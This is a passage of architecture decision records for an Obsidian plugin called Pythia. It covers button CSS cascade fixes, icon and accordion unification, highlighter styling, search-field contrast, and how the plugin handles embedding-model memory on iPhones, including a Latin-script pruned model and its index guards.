| `.is-tablet button:not(.clickable-icon)` | (0,2,1) | **padding** |
| `.is-phone .modal .setting-item-control button:not(.clickable-icon)` | (0,4,1) | **width: 100%**, margin |
| `.is-phone .modal .setting-item-control button` | (0,3,1) | **padding: 10px** |

The pre-#184 per-button rules each began with `all: unset`, which quietly cleared the bare rule's height and padding. ADR-188 moved the look into `.pb` without it, and four rules got through:

- **Every text button, link, segment and tab took Obsidian's input height** (about 30px). `.pb` sets `min-height` but never `height`.
- **On an iPad, most roles took `4px 20px` padding.** `.is-tablet …` is (0,2,1) and beat `.pb`'s (0,2,0).
- **In the settings dialog on a phone, each effort segment was stretched to full width with 10px padding.** The segments live in a Setting control.
- **A disabled Send (*Optimizing…*) was dimmed to 0.7**, which ADR-187 had ruled out.

A test for these could not see them, because its stand-in rules did not set height or padding. Two further defects came from the review: the model segment lost its ellipsis (`.pb` is a centred inline-flex, which `text-overflow` does not reach), and the search panel's clear ✕ ignored `hidden` (any author `display` beats the UA's `[hidden]`; pre-existing, since `.p-switcher-clear` set `display: flex`).

**Decision.**
- **The `.pb` base names every property the bare `button` rule sets** that a role would otherwise inherit: `height: auto`, `width: auto`, `corner-shape: round`, alongside the display, font, padding, border, radius, colour and shadow it already set.
- **Each role restates its padding at (0,3,0)**, above the tablet rule.
- **`.modal.pythia-modal .setting-item-control button.pb.pb`** (0,5,1) resets width, margin and padding. It out-ranks the phone-modal rules instead of relying on load order, which a theme can change.
- `.pb:disabled` sets `opacity: 1`; only non-primary roles dim to 0.5.
- `:is(.pythia-view, .pythia-modal) [hidden] { display: none !important }`: `hidden` must hide whatever sets `display`.
- `.pythia-view .pb.p-inst-model { display: block }`, so the model name ends in an ellipsis again.
- **Measured, not guessed, from now on.** `scripts/obsidian-button-rules.mjs` (`npm run check:obsidian-cascade`) reads `app.css` straight out of the installed `.asar`, with no dependency. It keeps every rule whose subject is a bare `button` under ancestors a Pythia button can have, prints them, and exits 1 when they differ from `tests/fixtures/obsidianButtonRules.ts`. The fixture copies the selectors and property names with **sentinel values**. `tests/obsidianCascade.test.ts` loads it before `styles.css` and fails if a sentinel reaches any role at rest, hovered, disabled, on a tablet or in a phone modal. All 8 of its cases fail on the stylesheet before this ADR.

**Corrections.**
- ADR-187's diagnosis of the Send hover is **not supported by the measured rule.** With `button:hover` at (0,1,1), the old `.p-send:not(.stop)` fill at (0,2,0) should have won. The grey hover in the report came from something else, probably the theme, and remains unexplained.
- `tests/buttonRoles.test.ts` keeps its stricter (0,2,1) stand-in, relabelled as what a theme might write. The two tests now answer different questions.
- **Not verified in Obsidian itself.** The rules are Obsidian's own, read from the installed file, but the cascade is replayed in happy-dom. A theme adds rules of its own that neither test sees.

### ADR-191 — One glyph for regenerate

*2026-09-20*

**Context.** Six controls re-run a generation or a rebuild, and they used two glyphs with no decision behind the split:
- `refresh-cw` (two chasing arrows): rename with AI, the summary card's regenerate, and the *Rebuild vault index* command;
- `rotate-cw` (one arrow): the fork anchor's and merge anchor's regenerate, and the glossary anchor's *Define again*.

At 12px the two are visibly different, so the same verb read as two actions. The audit turned up two related gaps. The summary card had no *outdated* signal, although the fork and merge anchors flag exactly that for the same kind of summary (ADR-128). And a term or person lookup whose model reply was empty returned `null` without a word, contrary to ADR-158.

**Decision.**
- **`REGENERATE_ICON = "refresh-cw"` in `ui/icons.ts`**, used by all six controls. `refresh-cw` was already on the three most recent controls and on the command.
- **The summary card flags an outdated summary with the anchors' rule**: something newer than the summary (the last message, or for the favorites card the newest favorite) turns the regenerate icon accent (`.is-stale`) and appends `· outdated` to the timestamp.
- **An empty definition reply says so.** `GlossaryService` shows `lookupEmptyReply` ("nothing was saved") for terms and people alike.

**Guards.** `tests/icons.test.ts` fails if `refresh-cw`, `refresh-ccw`, `rotate-cw` or `rotate-ccw` is written as a literal anywhere outside `ui/icons.ts`, if the set of files using the constant changes, if the summary card's marker is missing (conversation and favorites), or if an empty lookup reply is silent. Five of its six cases fail on the previous code; the sixth is the negative case. The test `Notice` mock now records what it was asked to show, so "silence is a bug" can be tested.

### ADR-192 — One accordion for the boxes above the conversation

*2026-09-20*

**Context.** The context inspector ("Kontext · ~4.2k") and the summary cards (conversation, favorites) are the same kind of thing: a collapsible box above the conversation, with a title, sometimes meta text on the right, and sometimes an action. They were two hand-built components that had drifted apart:
- white fill (`--background-primary`) vs grey (`--background-secondary`);
- a 13px faint icon vs a 14px muted one;
- a muted title vs a normal one;
- a hover fill on one only;
- ▸/▾ as text characters on both, which do not follow the icon set.

Neither header could be reached from the keyboard: each was a `div` with a click handler. The summary card also held its regenerate button inside that clickable header.

**Decision.**
- **`ui/accordion.ts` builds both.** `buildAccordion(parent, { cls, icon, title, open, onToggle })` returns `root · toggle · meta · actions · body`, and `setAccordionOpen` opens or closes one from outside (the summary cards fold when scrolled away). Each keeps its own class (`.p-inspector`, `.p-summary-card`) for its body's layout.
- **The header is a `<button>`** with `aria-expanded` and `aria-controls`, so Tab, Enter and Space work and a screen reader hears the state. **Actions sit beside it** (`.p-acc-actions`), never inside: a button inside a button is invalid, and the inner click would also toggle the box.
- **One rule set, `.p-acc*`.** `--background-secondary`, the surface the design system names for summary chrome, applies to both. A 12px `chevron-right` rotates to point down when open (no transition, ADR-155), with a 12px muted icon, a 600 title in `--text-normal`, a mono 10px meta slot and a hover fill on the toggle. Because the toggle is a button, it names every property Obsidian's button rules set (ADR-190), and `tests/obsidianCascade.test.ts` covers it.

**Guards.**
- `tests/accordion.test.ts` checks the toggle's semantics and that actions stay outside the toggle.
- It checks that the summary card is built this way in the real view.
- It checks that neither controller still hand-builds a header or uses a text chevron.
- `tests/buttonRoles.test.ts` lists `p-acc-toggle` as an allowed non-role button.

**Consequences.**
- The context box turns grey like the summary cards.
- Summary cards previously toggled from a click anywhere on the header row; now the toggle covers the row except the ↻ action.

### ADR-193 — One icon per source type

*2026-09-20*

**Context.** Internal and external links used different kinds of marks in different places. A note was wrapped in faint `[[ ]]` in the reference row and the context box (ADR-068), bare in the sources row (ADR-153), bold as a template (ADR-177), and italic when vault search had pulled it in. A web source was numbered and trailed a `↗` *character*. So the same fact, "this is a note" or "this is the web", was spelled five ways, with one mechanism for notes and an unrelated one for the web. Colours were a hard-coded `--color-accent`, while the links rendered in the answer above use Obsidian's `--link-color` / `--link-external-color`, which a theme can restyle.

Three options were drawn in the audit page: today, Obsidian-native (a bare note link plus Obsidian's external-link icon), and one icon per source type. The reporter chose the last.

**Decision.**
- **A reference leads with the icon of the control that brings it in**, from `SOURCE_ICONS` in `ui/icons.ts`:
  - `file-text`: an attached note, and a cited vault note;
  - `library`: a note vault search pulled in (the vault-context toggle);
  - `layout-template`: a template (the template button);
  - `globe`: a web page (the web-search toggle);
  - `save`: a note the conversation wrote (the save button's floppy);
  - `pencil-line`: the passage a rewrite will replace (also the rewrite card's icon).
- `appendSourceIcon` draws it at 12px in `--text-muted` (faint fails 3:1), with `aria-hidden`: the name beside it stays the link.
- **The toolbar reads the same map**: the template button, the web toggle, the vault toggle, the *Toggle vault context* command and the rewrite card. The icon on a pill is the icon on the control that made it.
- **No more `[[ ]]` and no more `↗`**, in the reference row, the context box and the sources row. The citation number stays first, ahead of the icon, matching the superscript in the prose (ADR-140). The run-in row labels stay words (ADR-140/153); the icons are for entries, which they could not tell apart before.
- **Existing emphasis stays:** a template or rewrite name is still bold, and an auto-retrieved note still italic and muted. The icon says the kind; the weight says it shapes the next answer.
- **Link colours are Obsidian's tokens**: `--link-color` / `--link-color-hover` / `--link-decoration-hover` for notes, `--link-external-color` and friends for the web. Each falls back to `--color-accent`.

**Supersedes** ADR-153's "web chips end with `↗`, the one mark separating them from notes" and its exception that "the context inspector keeps its brackets". The run-in label decision of ADR-153 stands.

**Guards.** `tests/linkIcons.test.ts` fails if UI code writes `[[`/`]]` as link text or a `↗` anywhere, or names a source icon anywhere but `ui/icons.ts`. It also fails if the reference row's pills lose their icons (template · note · output checked in the real view) or if the toolbar's template, web and vault buttons stop sharing them. All four cases fail on the previous code. `tests/sourcesRow.test.ts` now asserts globe, file-text and layout-template in their rows, and the number ahead of the icon. The shared `obsidian` mock's `setIcon` records `data-icon`.


### ADR-194 — The highlighter stroke is the family's, not Pythia's

*2026-09-20*

**Context.** Pythia, Vizardry, Schreibstube and Klartext are one author's. A reader should be able to tell that from the UI, and a mark on a run of text is the one place it shows without any of them coupling to the others. Measured in the running app, every mark the family drew was a different pen:

| mark | strength | geometry |
|---|---|---|
| Klartext `==highlight==` | 70 | `104deg`, feathered landing and lift, square ends, no halo |
| Pythia favorite (ADR-090) | 32 | `-100deg`, `1em 0 1em 0` corners, white text-shadow |
| Pythia fork origin | 32 | the same |
| Schreibstube diff insert | 312 | a flat slab from `--background-modifier-success` |

Strength is the Euclidean RGB distance of the painted fill from the page, sampled over the flat middle of the stroke. The spread was a factor of ten.

Two things made it worse than a table suggests. The theme's `mark` selector is unscoped, so an answer containing `==highlight==` paints the theme's stroke **inside this panel** — the two pens sat in one paragraph, leaning opposite ways. And ADR-090's ink read `--text-highlight-bg` raw, which Klartext defines as `rgba(255,200,40,0.30)` and Obsidian's default theme as near-solid yellow, so the same rule painted at half the theme's strength under one and a fifth under the other.

**Decision.** Pythia's marks take the marker-pen stroke: 104deg, ink in over the first half character and out over the last sixth, square ends, one stroke per wrapped line, and the ink composited to land 60–140 from the page. *(Amended by ADR-197: this ADR originally named Klartext the baseline and had the stroke copied in from a `kit/highlight.css` in that repo. The geometry is unchanged and is now Pythia's own — no file is shared and no guard compares the two.)*

- **The pen is shared, the ink is not.** Both marks draw with one rule; `--hl-ink` is the only thing that differs. A shared hue would say the marks are the same thing.
- **ADR-090 is superseded.** The asymmetric corners and the text-shadow halo are gone. They were ported from smsag.de's `a:hover`, where nothing else was drawing a marker; here the theme's own stroke lands beside them.
- **The ink is a named colour composited onto the page**, never `--text-highlight-bg` raw: `color-mix(in srgb, var(--color-yellow) 26%, var(--background-primary))` for a favorite, `var(--color-accent) 34%` for a fork origin. Opaque and predictable under any theme, and both land in the family's 60–140 band (69 and 67, measured).
- **The flash animates `background-color`**, a wash behind the stroke. It used to replace `background`, which dropped the gradient for the duration; animating `--hl-ink` instead would step rather than fade, since a custom property does not interpolate without `@property`.

**Not adopted from the theme.** Its opaque inks and `mix-blend-mode`. Live Preview splits one highlight into a span per formatting change, so two feathered ends overlap and translucent tints would add up darker; a plugin wraps a selection in one element and never meets that case. `mix-blend-mode` is also fragile here — any ancestor with `transform`, `filter` or `opacity` ends the blend.

**Guards.** `tests/highlightStroke.test.ts` pins every number of the stroke, that both marks are drawn by one rule, that the ink is a composited named colour and never `--text-highlight-bg`, that `box-decoration-break: clone` survives (anchored — a bare substring check passes on the `-webkit-` copy alone), and that radius, text-shadow and box-shadow stay where they belong. **Amended by ADR-197**: the numbers are Pythia's own and this test is the only thing holding them. There is no kit file and no cross-repo drift guard.

**Consequences.** A favorite and a fork origin are twice as strong as before and no longer rounded. The merge link's dashed underline (ADR-130) and the term's dotted one (ADR-136) are unaffected — they are the underline vocabulary, a different signal, and they still stack on top of a highlighter fill (ADR-157).

### ADR-195 — The plugin icon inherits Obsidian's stroke width

*2026-09-20 (made 2026-09-16 as "ADR-168" on a long-lived branch; renumbered on merge)*

**Context.** In a sidebar tab row, Pythia's icon read darker than its neighbours. Measured in Obsidian 1.13.7 over the debugging port, the colour is the same as core's (rgb(87, 87, 87) inactive); the stroke is not. Obsidian styles `.svg-icon` with `stroke-width: var(--icon-stroke)` (1.75px in a tab, other values in the ribbon and menus), and a Lucide icon carries no attribute of its own, so it inherits whatever the context sets. ADR-164 drew the registered icon with `stroke-width="2"` on its group. That blocked the inheritance, and because the group's `scale()` multiplies the stroke with the geometry, the pin was never in core's units: the icon drew at 8.33% of its width against every neighbour's 7.29%, 14% heavier, which reads as a darker glyph rather than a bolder one.

**Decision.** `PYTHIA_ICON_SVG` carries no `stroke-width`. The icon behaves exactly like a Lucide icon at every size, with no value of ours to keep in step; in the running app it measured 7.29%, the same as core's. `assets/logo.svg` keeps `stroke-width="2"`: a standalone file has no stylesheet to inherit from, and 2 on the 24-unit grid is Lucide's own.

**Guard.** `tests/pluginIcon.test.ts` fails if the group or any shape carries a `stroke-width`.



### ADR-196 — Nine button roles, each claiming everything Obsidian sets

*2026-09-20*

**Context.** ADR-188 gave every Pythia button one of nine roles and ADR-190 measured the ten Obsidian rules each role has to out-rank. That work is the most complete button treatment in the family, so it is the baseline — but it lived only here, as 253 lines of `styles.css` that another plugin could read and nothing more.

Two things were measured across the family first. Schreibstube's one styled button claims layout only — no background, border, radius or colour — so Obsidian's ten rules reach it unopposed. And Klartext's `button:not(.mod-cta):hover` carried `!important`, which no plugin can out-rank at any specificity: every role here hovered to the theme's grey, including the accent-filled primary, whose white label then sat on `#f2f2ee` at **1.12:1**. That is fixed in the theme, not here — the theme keeps the rule, which is doing something useful for plugins that define no hover, and drops the `!important`.

**Decision.** Two things, both about this stylesheet only.

- **The base claims every property Obsidian's bare `button` rule sets** — height, width, padding, min-height, border, radius, corner-shape, shadow, background, font-family, size, weight, line-height, and colour with its `-webkit-text-fill-color` twin. A role that forgets one inherits the host's; that is how all nine started.
- **A four-property colour contract**, each read as `var(--btn-X, <Obsidian token>)` so the set is coherent with nothing overridden: `--btn-accent`, `--btn-on-accent`, `--btn-error`, `--btn-warning`. Pythia overrides exactly one — `--btn-on-accent` points at ADR-154's contrast-computed `--p-on-accent`. The contract is what makes a surface's own label colour one property rather than a rewritten rule.
- **The rules do not decide which role a button takes.** That stays where the button is created, and `tests/buttonRoles.test.ts` still fails when one is created without a role.

**What this ADR first said, and why it changed.** It shipped the role set as `kit/button.css` with three placeholders, called it the family's canonical text, and held `styles.css` byte-identical to it so another plugin could copy the file. **ADR-197 withdraws that.** The file and `tests/buttonKit.test.ts` are gone. A test that fails because a sibling repository changed is coupling however the bytes are stored, and the extensions are meant to be separate at all times. Another plugin reaching the same nine roles writes them out itself.

**Guards.** `tests/buttonRoles.test.ts` (every button names a role; each role keeps its label and fill at rest and hovered; every colour is read through its contract property and `--btn-on-accent` is the only one overridden) and `tests/obsidianCascade.test.ts` (no sentinel from Obsidian's ten measured rules reaches a role). Both flatten the contract's `var()` fallbacks, which happy-dom does not resolve. Both test this repository against its host, and name no other repository.

**Addendum, 2026-09-20.** The contract was incomplete where it was least visible: `pb-chip-warn` built its border and fill with `color-mix(… var(--color-orange) …)`, reading the Obsidian token directly instead of `var(--btn-warning, …)`. A surface that set `--btn-warning` got a themed label on an unthemed chip. Both tints now go through the contract, which changes nothing while the property is unset — measured in Obsidian, the chip paints `color(srgb 0.92549 0.458824 0 / 0.14)` either way — and moves with it when it is set. The `never reaches a contract colour directly` test is what found it and is what keeps it.

**Consequences.** Nothing renders differently: verified in Obsidian, all six measurable roles paint the same hover fill as before the extraction and after the withdrawal.

**Addendum, 2026-09-22 — the role base declares `touch-action: manipulation`.** iOS holds the first tap back while it waits to see whether a second one follows, because two taps mean zoom, and during that wait the tap can be lost — most easily when the element changes underneath it. Obsidian exempts its **own** controls by marking them `.is-clickable` or `.clickable-icon`, both of which carry `touch-action: manipulation` in app.css; a button built here is neither and declared nothing, so it got a wait the app's own controls do not. That is why a plugin's buttons can feel slower to a thumb than Obsidian's. `.p-sheet` keeps `touch-action: none` for its drag-to-dismiss, which already covers everything inside it. Reported against the sibling plugin on an iPhone — every button, not one — and fixed here for the same reason rather than because it was reproduced: this environment is Chromium and the behaviour is WebKit's. `tests/buttonRoles.test.ts` fails if the base stops declaring it.

---

### ADR-197 — Align on the design; implement it separately

*2026-09-20*

**Context.** ADR-194 and ADR-196 gave the extensions a shared highlighter stroke and a shared button role set, and delivered both as `kit/` files — the highlighter's in Klartext, the buttons' here — each with a guard that failed when a copy drifted from its original. The goal was a recognisable shared identity. The delivery was coupling.

Three concrete symptoms, none visible from one repository:

- A byte-identity test means a sibling's change is a red build here. Schreibstube could not alter its own buttons without failing a test against a file that came from Pythia.
- Source comments named other repositories as authority (*"the canonical text"*, *"Klartext is the baseline"*), so a reader of one repo could not find out why a number is that number without leaving it.
- Klartext carried a file whose whole purpose was to be copied by plugins. That made a theme a dependency of plugins that must work under **any** theme — and its unmerged branch a blocker for two of them.

**Decision.** The shared identity is agreed **outside** the repositories and written out **inside** each one, by hand, in that repository's own idiom.

- **No repository holds another's canonical text.** No `kit/` directory, no copied partial, no placeholder substitution.
- **No guard names a sibling.** Every test compares this repository against Obsidian, its own stylesheet, or its own source — never against another project. `tests/buttonKit.test.ts` is deleted; `tests/highlightStroke.test.ts` keeps its assertions and drops the claim that the numbers are borrowed.
- **Each repository states its own values with the reasoning**, in the comment above the rule and in its own docs. Duplicated prose is the price of independence and it is cheap. A reader of `styles.css` now finds the 60–140 ink band and why the angle is 104deg without leaving Pythia.
- **The values stay identical today** because they were chosen once for reasons that apply to all three, and each is free to diverge tomorrow without asking anyone.

**Consequences.** Nothing renders differently anywhere. Klartext stops being a dependency, so its branch stops blocking the plugins. The cost is real and accepted: a future change to the stroke or the roles is now three edits in three repositories rather than one edit and two re-copies, and nothing will fail if only two of them are made. The list that holds the family honest is a document, not a build step.

---

### ADR-198 — A search field's boundary is a control's boundary

*2026-09-22*

**Context.** The conversation panel's search row was drawn with `border-bottom: 1px solid var(--background-modifier-border)`. Measured in Obsidian 1.13.7, that paints the row's edge at **1.23:1** under Klartext and **1.19:1** under the default theme. WCAG 2.2's 1.4.11 asks **3:1** for the boundary of a user-interface component, and this row *is* the component: there is no box around the field, so the rule is the entire affordance. It had no focus state at all — the field is 17px of transparent text beside a loupe, and the only thing that changed when it took focus was the caret.

That token is not at fault. `--background-modifier-border` is a hairline **between surfaces** and is meant to be quiet; it is the right thing for a divider and the wrong thing for a control. The same mistake was found in all three of the family's search surfaces and in Obsidian's own — under the default dark theme its form-field fill and its border are both `#2e2e2e`, so a field drawn as fill-plus-border has a boundary of exactly 1.00:1.

**Decision.** The row keeps its silhouette — no box, the panel's own ground, one rule underneath — and that rule is held to 3:1.

- **`--p-field-rule`, mixed from `--text-normal`**, never a named colour (hard rule 3) and never a border token. A plugin does not get to know the theme, so the rule is derived from one the theme must define.
- **Two percentages, not one: 53% light, 42% dark.** White sits at the end of the luminance scale and a dark ground does not, so a single mix lands at 3.1:1 on one and 2.2:1 on the other. Obsidian sets `.theme-light` and `.theme-dark` on `<body>` itself, so this asks nothing of any particular theme.
- **Focus is the rule thickening to 2px in the accent, and nothing else.** On the *row*, because the loupe and the ✕ are part of the same control; never a ring, which `.p-history` clips along its top edge into something that reads as a rendering fault. The second pixel comes out of the padding, so the row never changes height. No transition — this is state (ADR-155).
- **The loupe moves from `--text-faint` to `--text-muted`**, the rule the button roles have lived by since ADR-188: faint is 2.3:1 on white and is not allowed on a control.

**Why the percentages can be tested at all.** They cannot be checked against "the theme". `tests/fixtures/themeGrounds.ts` records `--background-primary` and `--text-normal` as measured in Obsidian 1.13.7 for the default theme and for Klartext, and `tests/searchField.test.ts` recomputes the composite and the contrast from them. That is evidence for two themes, not a proof for all of them, and the fixture says so. Klartext is the binding case in both modes — its body text is softer than Obsidian's, so the same mix lands paler.

Painted and sampled off the screen: **3.45 / 3.07** light and **3.20 / 3.12** dark, for the default theme and Klartext respectively, against 1.19 / 1.23 before.

**Consequences.** The same decision is being made separately in the theme and in the sibling plugin, each in its own idiom and with its own guard — ADR-197 is what forbids a shared file, and nothing here names another repository. The cost is the familiar one: three edits rather than one, and a number that could drift. What the guard holds is the *requirement* (3:1 against the grounds we measured), not the value, so a drift that still clears the bar is not a failure and a drift that does not is.

---

### ADR-199 — A phone embeds with the model it can hold

*2026-09-22*

**Context.** On an iPhone, Obsidian hard-reloaded every minute or two once vault context was switched on. Attached to the phone (`ios_webkit_debug_proxy` on the WebContent inspector, `idevicesyslog`, `idevicecrashreport`), the cause was unambiguous: `memorystatus: killing_specific_process pid … [com.apple.WebKit.WebContent] (per-process-limit …) 2097203KB` — iOS killed Obsidian's web process at ~2 GB, one second after `[Pythia] embedding: worker (blob)`. Measured on an iPhone 15 Pro Max, iOS 26.6.2, each run in a fresh process, with a ballast allocation to locate the baseline:

| Web process | footprint |
|---|---|
| Obsidian + the user's 14 plugins, no model | ≈ 640 MB |
| + English `all-MiniLM-L6-v2` loaded | ≈ +130 MB |
| + multilingual `paraphrase-multilingual-MiniLM-L12-v2` loaded | ≈ +900–1 000 MB (bmalloc ≈ 1 280 MB, JS heap 4 MB) |

With the multilingual model resident the process sat at ~1.65 GB, and the first inference — or any other plugin's allocation — crossed the limit. **Batch size was not the lever**: batch 1 died like batch 16. The spike is the model load itself (a 250 k-token vocabulary, against the English model's 30 k). Three things made one crash a loop:

1. The index was never complete, so the next send started the same build again.
2. The fallback chain (blob Worker → resource Worker → iframe) treats every failure as a refusal. After `RangeError: Out of memory` it loaded the model twice more, the last time on the UI thread — every backend shares the one process.
3. Obsidian's own `app:reload` keeps the same WebContent process; only a kill or a force-quit returns the memory.

**Decision.** Three changes, plus the status the user could not see.

- **A phone embeds with a model marked `mobile`** — `effectiveEmbeddingModel(setting, isMobile)` in `models/embeddingModels.ts`, the ONE answer to "which model runs here". The multilingual model is `mobile: false` (measured, recorded on the config); a phone uses `MOBILE_EMBEDDING_MODEL_ID` (English) instead. **The setting is never rewritten** — it syncs through data.json, and storing the substitute would move the desktop too (principle 6). Index files are named per model, so the phone builds `vault-embeddings-xenova-all-MiniLM-L6-v2.bin` beside the desktop's multilingual one and neither disturbs the other. Every reader goes through `plugin.activeEmbeddingModelId()`; `VaultRagService` receives it as `deps.modelId`.
- **Out of memory ends the fallback chain** (`services/embedding/memoryError.ts`). A refusal still falls through — that is what the chain is for. Memory exhaustion throws `EmbeddingOutOfMemoryError` instead of loading the model again into the same heap.
- **A build the OS kills leaves a witness** (`services/embedding/buildGuard.ts`). A marker is saved before the build and removed when it ends; finding it at the next start means the last build never reached its end. After **two** in a row, automatic builds pause — one `Notice` per session — until the user presses *Build now*. Two, not one: iOS also ends backgrounded apps and people swipe Obsidian away, and a single interruption should resume by itself. The marker lives in Obsidian's vault-scoped, **per-device** localStorage, never in data.json — it records this device's crash, and a synced copy would pause a desktop that never crashed. A caught error ends the marker (the process survived to report it) **except out of memory**, which is the same event one allocation short of the kill. A normal unload mid-build ends it too.
- **The settings tab says where the index stands** (`services/embedding/indexStatus.ts`, `ui/vaultIndexStatusSetting.ts`). Seven states — not built · building n/N · ready · unfinished · out of date · failed (out of memory named as such) · paused — each saying what to do, plus a detail line (model, `(mobile)` when substituted, engine, "off by default"). It never loads the model: a session that has not built reads the file's header (`peekIndexMeta`), so a complete index on disk says *ready* rather than the old "Idle — the index builds on first use". It follows a running build live and unsubscribes itself once its row has left the DOM. *Build now* finishes or updates keeping the rows; *Rebuild index* discards and starts over. Each section of the embedding settings opens with a plain explanation of what it does, and the model row says which model this device runs and why.

**Not done.** The related-conversations index (ADR-109) is not behind the guard: it is built only when the user asks for related conversations (the background warm is desktop-only, ADR-169), so it cannot loop on its own. It does use the effective model, so a phone no longer loads the multilingual model for it either. Recorded as D-39.

**Guards.** `tests/embeddingModelRule.test.ts` fails if a phone can ever be handed a non-mobile model, and — scanning code, not comments — if any file other than `main.ts` (two reads: the resolver and the "substituted?" comparison) and the settings control reads `settings.embeddingModelId`. `tests/buildGuard.test.ts` pins the marker's validation, the two-deaths rule, and that a write failure is logged. `tests/vaultRagGuard.test.ts` drives the service: a mark during a build and none after; no automatic build — not even a constructed provider — after two deaths; resume after one; *Build now* clears the history; ordinary failure clears, out-of-memory keeps; unload clears; and status read from the header without constructing a provider. `tests/embeddingProviderFactory.test.ts` asserts the chain stops at out-of-memory and still falls through on a refusal. `tests/indexStatus.test.ts` gives every state its own filled headline.

**Consequences.** On a phone, vault context and related conversations work, with the English model's limits: German text is matched mainly through shared words, and a question in one language no longer finds a note in the other by meaning. For a mostly-English vault that is a small cost; the desktop keeps the multilingual model unchanged. Phone and desktop can return different related conversations and retrieved notes, since they index with different models. The embedding strings moved to `locales/embedding.{en,de}.ts` — the per-feature split engineering-review #301 proposed — which took both tables back under the file-size default, and the dead-key test now scans subdirectories, which it silently had not.

---

### ADR-200 — A phone runs the multilingual model with a Latin-script vocabulary

*2026-09-22*

**Context.** ADR-199 gave phones the English model because the multilingual one crashed them, and recorded the cost as D-40: on the phone, a question in one language no longer found a note in the other by meaning. For a vault that is mostly English with German questions, that is the case that matters most. "Just use a leaner multilingual model" was surveyed and does not exist for this runtime: every multilingual model with a transformers.js build carries a vocabulary of 120k–500k pieces (multilingual-e5-small shares this model's 250k exactly; jina-v2-de has 61k but wider layers and a bigger file), and on a MiniLM-sized model the vocabulary *is* the memory.

Where the memory goes, measured with the runtime Pythia bundles (Node, same WASM): of the full model's ≈ 600 MB on a Mac, the 17 MB `tokenizer.json` expands to **153 MB of JS heap** and the 96 MB int8 embedding table drives a **332 MB WASM heap**; the twelve transformer layers are ~22 MB. Counting by script: 110k of the 250k pieces are Latin, 97k are CJK/Arabic/Devanagari/Thai and other scripts, 32k Cyrillic, 5k Greek.

**Decision.** Publish a variant of the same model with its vocabulary cut to Latin-script pieces, and let a phone run *that* for a multilingual setting.

- **The rule is by script, not by usage.** Every piece that is Latin or script-neutral (digits, punctuation, symbols, marks) is kept, plus every single-character piece of any script. A Latin-script string can only segment into kept pieces, so its segmentation — and its vector — is identical to the full model's: **cosine 1.000000 with identical token counts on 413 texts** (thirteen sentences in nine languages plus 400 chunks of the reporter's vault; `npm run model:verify`). Pruning to the pieces one vault uses was tried first and is **not** exact: new Italian and Spanish sentences fell to cosine 0.44–0.53, and 55 of 400 vault chunks re-segmented. Other scripts fall back to single characters and degrade instead of producing `<unk>`.
- **Measured on the iPhone** (fresh process, 16-chunk batch embedded, then ballast to the pressure line): **≈ +370–400 MB**, against +900–1 000 MB for the full model and +130 MB for English; the process then absorbed a further ~1 GB before the kill. 128 507 of 250 002 pieces; 72 MB `q8` file, 4.7 MB tokenizer.
- **The variant is a `variantOf` the full model**, never a dropdown entry: `effectiveEmbeddingModel` prefers a mobile variant of the chosen model over `MOBILE_EMBEDDING_MODEL_ID`, and `SELECTABLE_EMBEDDING_MODEL_IDS` is what settings offer. Its `relatedFloors` are the family's — not re-measured, because the same vectors have the same distribution — and a test holds dim, pooling, window and floors equal.
- **Index files are named by vector family** (`vectorFamily(id)` in `VaultIndexStore`), and `scopeSignature` uses the family too. A phone on the variant therefore reads the index the desktop built and keeps it fresh, instead of building its own — most of the phone's work is gone, not just made smaller. Both devices already wrote the same file when they ran the same model; nothing new about sync conflicts is introduced.
- **Reproducible, and published as a fork.** `scripts/prune-embedding-model.py` builds the variant from the upstream files (Apache-2.0; the model card credits the original) and is what produced the published files byte for byte; `scripts/verify-pruned-model.mjs` is the equivalence check. It lives at `LATIN_VARIANT_REPO_ID` on Hugging Face because that is where Pythia's model loader already fetches from, and the alternative — the desktop pruning and syncing 77 MB through every vault — was weighed and declined: more plugin code, a quota cost per vault, and phones without a desktop left on English.

**Not done.** The English model stays the stand-in for anything that has no variant. Non-Latin scripts are the one thing the variant gives up, and the settings note says so (`embeddingModelLatinNote`). The full model's own cross-language retrieval quality on this vault is still unmeasured (D-13) — pruning does not change it, so the measurement is unaffected.

**Guards.** `tests/embeddingModelRule.test.ts`: a phone with the multilingual setting runs the variant, not English; exactly one variant exists and is mobile; a variant equals its family in dim, pooling, window, chunk size, floors and `relatedMinScore`, and declares what it gives up; variants never appear in `SELECTABLE_EMBEDDING_MODEL_IDS`; a full model is its own family. `tests/vaultIndexStore.test.ts`: the variant and the full model name the same file. `tests/vaultRagGuard.test.ts`: the same scope signature, and a complete desktop index reads as *ready* on the phone without loading a model. `tests/embeddingSettings.test.ts`: the dropdown offers the two full models only; the desktop note names the variant and its limit.

**Consequences.** A phone keeps cross-language matching and returns the same related conversations and retrieved notes as the desktop, from the same index. D-40 closes. ADR-199's English substitution remains the general rule for a model with no variant.

**Addendum, 2026-09-22 — verified on the device with the shipped build.** The published model matches `npm run model:prune` byte for byte (all six files). On the iPhone the plugin resolved `…-latin` by itself and built the vault index (51 notes) on the blob Worker in 6.5 min; the file synced back to the desktop. Then two back-to-back full rebuilds in one process: 13 min, **no memory warning during either**. The one warning in that process fired as the model *loaded* (1 640 MB, WebKit's warning line, ~400 MB under the kill) and not again — the load is a transient peak (the model bytes, the Cache API copy and the tokenizer parse coexist for a moment), the builds do not accumulate. Measured with the bundled runtime on a Mac, the WASM heap stays at 215 MB through 300 batches of 121 different lengths, so the model's memory does not scale with the vault. Recorded as D-41: the load peak is the remaining margin.

---

### ADR-201 — Review fixes to the phone's embedding model and its index

*2026-09-22*

**Context.** A review of #200 (ADR-199/200 as merged) found four defects. Two change behaviour a user would notice; two are validation and wording.

**Decision.**

- **A shared index row is reused only by a device that would have produced it** (`services/embedding/rowProvenance.ts`). ADR-200 keys index files by vector family, and the variant's vectors equal the full model's for Latin-script text only. A row the phone wrote for a note containing a Cyrillic, Greek or CJK word carried the same content hash as the desktop's, so the desktop reused the phone's degraded vector forever. Now the variant writes `<hash>~latinScript` for text with a non-Latin letter (`isLatinExact`) and the plain hash for everything else; the full model accepts only the plain hash and re-embeds a tagged row; the variant accepts both — the full model's vector is the better one, and refusing it would make the devices overwrite each other on every sync. One decision, `resolveRowHash`, used by the vault index (full sync and `updateNote`) and the conversation index. The tag lives inside the hash string both services already compare, so no format change and no invalidation of existing files.
- **Paused means paused, whatever the file says.** `status()` exempted a complete index from `paused`, but a paused session never loads the model — not even to embed a query — so vault context was dead behind a green "Ready" and a disabled *Build now*, the one control that recovers it without discarding the index. The ordinary way to get there: every session's first send runs the incremental sync under the guard, so two background kills during it pause a vault that was complete. The paused headline now says vault context stays off until *Build now*, and that what is indexed is kept.
